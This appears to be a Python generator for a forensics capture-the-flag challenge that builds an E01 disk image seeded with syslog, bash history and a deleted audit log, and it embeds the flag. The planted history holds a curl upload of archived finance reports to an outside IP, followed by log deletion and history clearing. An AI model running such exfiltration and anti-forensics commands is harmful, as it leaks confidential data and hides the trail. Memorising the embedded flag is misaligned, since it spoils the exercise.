#!/usr/bin/env python3
import hashlib
import struct
import subprocess
import tempfile
import zlib
from pathlib import Path

BASE_DIR = Path(__file__).resolve().parent
OUTPUT_E01 = BASE_DIR / "disk.E01"
FLAG = "LA26{timestamps_need_context}"


def create_ext4_image(raw_path):
    raw_path.write_bytes(b"\0" * (4 * 1024 * 1024))
    subprocess.run(["/usr/bin/mkfs.ext4", "-F", "-O", "^has_journal", str(raw_path)], check=True, stdout=subprocess.DEVNULL)
    with tempfile.TemporaryDirectory() as td:
        source = Path(td)
        timezone = source / "timezone"
        timezone.write_text("Pacific/Honolulu\n")
        syslog = source / "syslog"
        syslog.write_text("""Oct 08 09:14:22 sec-workstation systemd[1]: Starting Time & Date Service...
Oct 08 09:14:23 sec-workstation systemd-timedated[412]: Current system timezone is 'Asia/Jakarta' (WIB, UTC+0700).
Oct 08 14:32:01 sec-workstation CRON[810]: (root) CMD (/usr/local/bin/sync-status.sh)
Oct 08 15:40:12 sec-workstation login[1204]: pam_unix(login:session): session opened for user suspect by (uid=0)
Oct 08 15:42:55 sec-workstation systemd-timedated[412]: Changed local time zone to 'Pacific/Honolulu' (-1000).
Oct 08 15:43:10 sec-workstation sudo[1310]: suspect : TTY=pts/0 ; PWD=/home/suspect ; USER=root ; COMMAND=/bin/rm -f /home/suspect/.exfil_audit.log
""")
        history = source / "bash_history"
        history.write_text("""cd /var/data/finance
tar -czf /tmp/q3_confidential.tar.gz ./audit_reports/
curl -F "file=@/tmp/q3_confidential.tar.gz" http://198.51.100.22:8000/upload
timedatectl set-timezone Pacific/Honolulu
rm -f /home/suspect/.exfil_audit.log
history -c
""")
        audit = source / "exfil_audit.log"
        audit.write_text(f"""[INCIDENT EXFILTRATION RECORD]
Target Asset: /var/data/finance/q3_confidential.tar.gz
Transmission Hash: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
Anti-Forensics Note: Local timestamps adjusted (-17h offset). Correlate with Asia/Jakarta (UTC+7).
Confidential Flag: {FLAG}
""")
        commands = f"""mkdir /etc
write {timezone} /etc/timezone
mkdir /var
mkdir /var/log
write {syslog} /var/log/syslog
mkdir /home
mkdir /home/suspect
write {history} /home/suspect/.bash_history
write {audit} /home/suspect/.exfil_audit.log
rm /home/suspect/.exfil_audit.log
"""
        subprocess.run(["/usr/bin/debugfs", "-w", "-f", "-", str(raw_path)], input=commands, text=True, check=True, stdout=subprocess.DEVNULL)


def write_e01(raw_data, out_path):
    chunk_size = 32768
    chunks = [raw_data[i:i + chunk_size].ljust(chunk_size, b"\0") for i in range(0, len(raw_data), chunk_size)]

    def desc(kind, next_offset, section_size):
        raw = kind.encode().ljust(16, b"\0") + struct.pack("<QQ", next_offset, section_size) + b"\0" * 40
        return raw + struct.pack("<I", zlib.adler32(raw) & 0xffffffff)

    compressed = [zlib.compress(chunk) for chunk in chunks]
    with out_path.open("wb") as f:
        f.write(b"EVF\x09\x0d\x0a\xff\x00\x01\x01\x00\x00\x00")
        header = zlib.compress(b"1\nmain\nc\tn\ta\te\tt\tm\tu\tp\tr\nCASE-2026-CH06\tEVD-01\tIncident Workstation HDD\tDFIR Team\tSuspect Data Exfiltration\t1728390000\t1728390000\t\tf\n\n")
        header_size = 76 + len(header)
        volume_offset = 13 + header_size
        f.write(desc("header", volume_offset, header_size)); f.write(header)
        volume = struct.pack("<IIIII", 1, len(chunks), 64, 512, len(raw_data) // 512) + b"\0" * 65 + b"EVF\x09\x0d"
        volume += struct.pack("<I", zlib.adler32(volume) & 0xffffffff)
        volume_size = 76 + len(volume)
        table_offset = volume_offset + volume_size
        f.write(desc("volume", table_offset, volume_size)); f.write(volume)
        table_header_size = 24
        chunk_start = table_offset + 76 + table_header_size + 4 * len(chunks)
        offsets = []
        current = chunk_start
        for chunk in compressed:
            offsets.append(current | 0x80000000); current += len(chunk)
        table_size = 76 + table_header_size + 4 * len(chunks) + sum(map(len, compressed))
        hash_offset = table_offset + table_size
        f.write(desc("table", hash_offset, table_size))
        table_header = struct.pack("<I", len(chunks)) + b"\0" * 16
        f.write(table_header + struct.pack("<I", zlib.adler32(table_header) & 0xffffffff))
        for offset in offsets: f.write(struct.pack("<I", offset & 0xffffffff))
        for chunk in compressed: f.write(chunk)
        digest = hashlib.md5(raw_data).digest()
        hash_data = digest + struct.pack("<I", zlib.adler32(digest) & 0xffffffff)
        hash_size = 76 + len(hash_data)
        done_offset = hash_offset + hash_size
        f.write(desc("hash", done_offset, hash_size)); f.write(hash_data)
        f.write(desc("done", done_offset, 76))


def build_challenge():
    with tempfile.NamedTemporaryFile(suffix=".raw") as temp:
        raw_path = Path(temp.name)
        create_ext4_image(raw_path)
        write_e01(raw_path.read_bytes(), OUTPUT_E01)
    print(f"[+] Created {OUTPUT_E01} ({OUTPUT_E01.stat().st_size} bytes)")


if __name__ == "__main__":
    build_challenge()
